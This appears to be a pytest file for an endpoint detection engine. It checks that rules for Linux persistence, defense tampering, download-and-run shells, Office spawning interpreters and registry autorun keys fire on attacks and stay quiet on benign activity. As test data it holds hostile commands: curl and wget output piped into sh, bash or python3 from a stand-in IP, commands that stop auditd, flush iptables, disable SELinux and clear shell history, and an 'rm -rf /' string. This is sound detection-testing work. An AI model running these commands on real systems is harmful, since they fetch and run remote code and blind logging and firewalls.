"""Each variation the December 2026 audit found, one assertion apiece (D-14, D-17, D-18).

The corpus scores a scenario as detected when its rule fires at all, so a scenario with three variations
could pass with two of them broken. These tests pin every one separately.
"""

from __future__ import annotations

import pytest
from sentinel_detect import Engine, StreamBuilder, SuppressionList
from sentinel_detect.rules_linux import _simple_commands

BASH, SH, SSHD = "/usr/bin/bash", "/usr/bin/dash", "/usr/sbin/sshd"
EXPLORER = r"C:\Windows\explorer.exe"
WINWORD = r"C:\Program Files\Microsoft Office\root\Office16\winword.exe"
PWSH = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"


def _rules(build) -> set[str]:
    b = StreamBuilder(host="h")
    build(b)
    return {d.rule_id for d in Engine(suppressions=SuppressionList([])).feed_stream(b.events)}


def _run(image: str, command_line: str) -> set[str]:
    return _rules(lambda b: b.process_create("X", image, parent_guid="S", parent_image=BASH, command_line=command_line))


def _write(image: str, path: str) -> set[str]:
    return _rules(lambda b: b.file_write("X", path, image=image))


@pytest.mark.parametrize("image,path", [
    ("/usr/bin/crontab", "/var/spool/cron/crontabs/root"),
    ("/tmp/apt", "/etc/cron.d/x"),
    ("/dev/shm/systemd", "/etc/systemd/system/x.service"),
    ("/usr/bin/bash", "/etc/systemd/system/ssh.service.d/override.conf"),
])
def test_linux_persistence_is_reported(image, path):
    assert "linux.persist.startup_location" in _write(image, path)


@pytest.mark.parametrize("image,path", [
    ("/usr/bin/dpkg", "/etc/cron.d/certbot"),
    ("/usr/bin/systemctl", "/etc/systemd/system/multi-user.target.wants/nginx.service"),
    ("/usr/bin/vim", "/etc/cron.d/.backup.swp"),
    ("/usr/bin/vim", "/etc/cron.d/backup~"),
    ("/usr/bin/dockerd", "/etc/systemd/system/docker-abc.scope"),
])
def test_linux_persistence_stays_quiet_for_system_tools_and_scratch_files(image, path):
    assert _write(image, path) == set()


def test_crontab_is_reported_gently_and_an_impostor_firmly():
    def detection(image, path):
        b = StreamBuilder(host="h")
        b.file_write("X", path, image=image)
        (d,) = Engine(suppressions=SuppressionList([])).feed_stream(b.events)
        return d.severity.value, d.confidence.value

    assert detection("/usr/bin/crontab", "/var/spool/cron/crontabs/sam") == ("medium", "low")
    assert detection("/tmp/apt", "/etc/cron.d/x") == ("high", "high")


@pytest.mark.parametrize("command", [
    "sh -c 'curl -s http://203.0.113.9/a | /bin/sh'",
    "sh -c 'curl -s http://203.0.113.9/a | sudo /usr/bin/bash'",
    "sh -c 'wget -qO- http://203.0.113.9/c | python3'",
    "bash -c 'bash <(curl -s http://203.0.113.9/b)'",
])
def test_download_and_run_variations(command):
    assert "linux.exec.remote_shell" in _run(SH, command)


@pytest.mark.parametrize("image,command", [
    ("/usr/sbin/iptables", "iptables --flush"),
    ("/usr/sbin/setenforce", "setenforce Permissive"),
    ("/usr/sbin/service", "service auditd stop"),
    ("/usr/bin/pkill", "pkill auditd"),
    ("/usr/bin/systemctl", "systemctl stop ufw.service"),
    (BASH, "bash -c 'cd /tmp && sudo systemctl stop auditd'"),
    (BASH, "bash -c 'unset HISTFILE; ./x'"),
    (BASH, "bash -c 'HISTFILE=/dev/null'"),
    (SH, "sh -c \"sh -c 'history -c'\""),
])
def test_linux_tamper_variations(image, command):
    assert "linux.defense.tamper" in _run(image, command)


@pytest.mark.parametrize("image,command", [
    (BASH, "bash -c 'grep -r \"systemctl stop auditd\" /etc'"),
    (SH, "sh -c \"git commit -m 'history -c fix'\""),
    (BASH, "bash -c 'echo \"ufw disable\" >> notes.txt'"),
    ("/usr/bin/systemctl", "systemctl disable apt-daily.timer ufw-helper"),
    ("/usr/bin/systemctl", "systemctl status auditd"),
    ("/usr/sbin/service", "service auditd status"),
    (BASH, "bash -c 'unterminated \"quote'"),
])
def test_linux_tamper_ignores_words_that_are_not_the_command(image, command):
    assert "linux.defense.tamper" not in _run(image, command)


def test_shell_strings_are_split_into_the_commands_they_run():
    assert _simple_commands("cd /tmp && sudo systemctl stop auditd | tee x; FOO=1 /usr/bin/env ls") == [
        ("cd", "cd /tmp"), ("systemctl", "systemctl stop auditd"), ("tee", "tee x"), ("ls", "ls")]
    assert _simple_commands("bash -c \"sh -c 'history -c'\"") == [("history", "history -c")]
    assert _simple_commands("echo 'a; rm -rf /'") == [("echo", "echo a; rm -rf /")]
    assert _simple_commands("x " * 10_000)[0][0] == "x"  # long input is cut, not refused


@pytest.mark.parametrize("child,details", [
    (r"C:\Windows\System32\rundll32.exe", None),
    (r"C:\Windows\System32\regsvr32.exe", None),
    (r"C:\Windows\System32\wbem\wmic.exe", None),
    (r"C:\Users\sam\AppData\Local\Temp\ps.exe", {"original_file_name": "PowerShell.EXE"}),
])
def test_office_starting_a_code_runner_is_reported_even_when_renamed(child, details):
    def build(b):
        b.process_create("W", WINWORD, parent_guid="E", parent_image=EXPLORER)
        b.process_create("C", child, parent_guid="W", parent_image=WINWORD, details=details)
    assert "exec.office_spawns_interpreter" in _rules(build)


def test_office_starting_an_ordinary_program_is_not_reported():
    def build(b):
        b.process_create("W", WINWORD, parent_guid="E", parent_image=EXPLORER)
        b.process_create("C", r"C:\Program Files\Adobe\Acrobat\Acrobat.exe", parent_guid="W", parent_image=WINWORD,
                         details={"original_file_name": "Acrobat.exe"})
    assert _rules(build) == set()


@pytest.mark.parametrize("key,fires", [
    (r"HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run", True),
    (r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce", True),
    (r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnceEx\001", True),
    (r"HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\RunNotification", False),
    (r"HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\RunMRU", False),
])
def test_autorun_means_the_key_itself(key, fires):
    def build(b):
        b.process_create("P", PWSH, parent_guid="E", parent_image=EXPLORER)
        b.registry_set("P", key, "x", value="y", image=PWSH)
    assert ("persist.autorun_registry" in _rules(build)) is fires
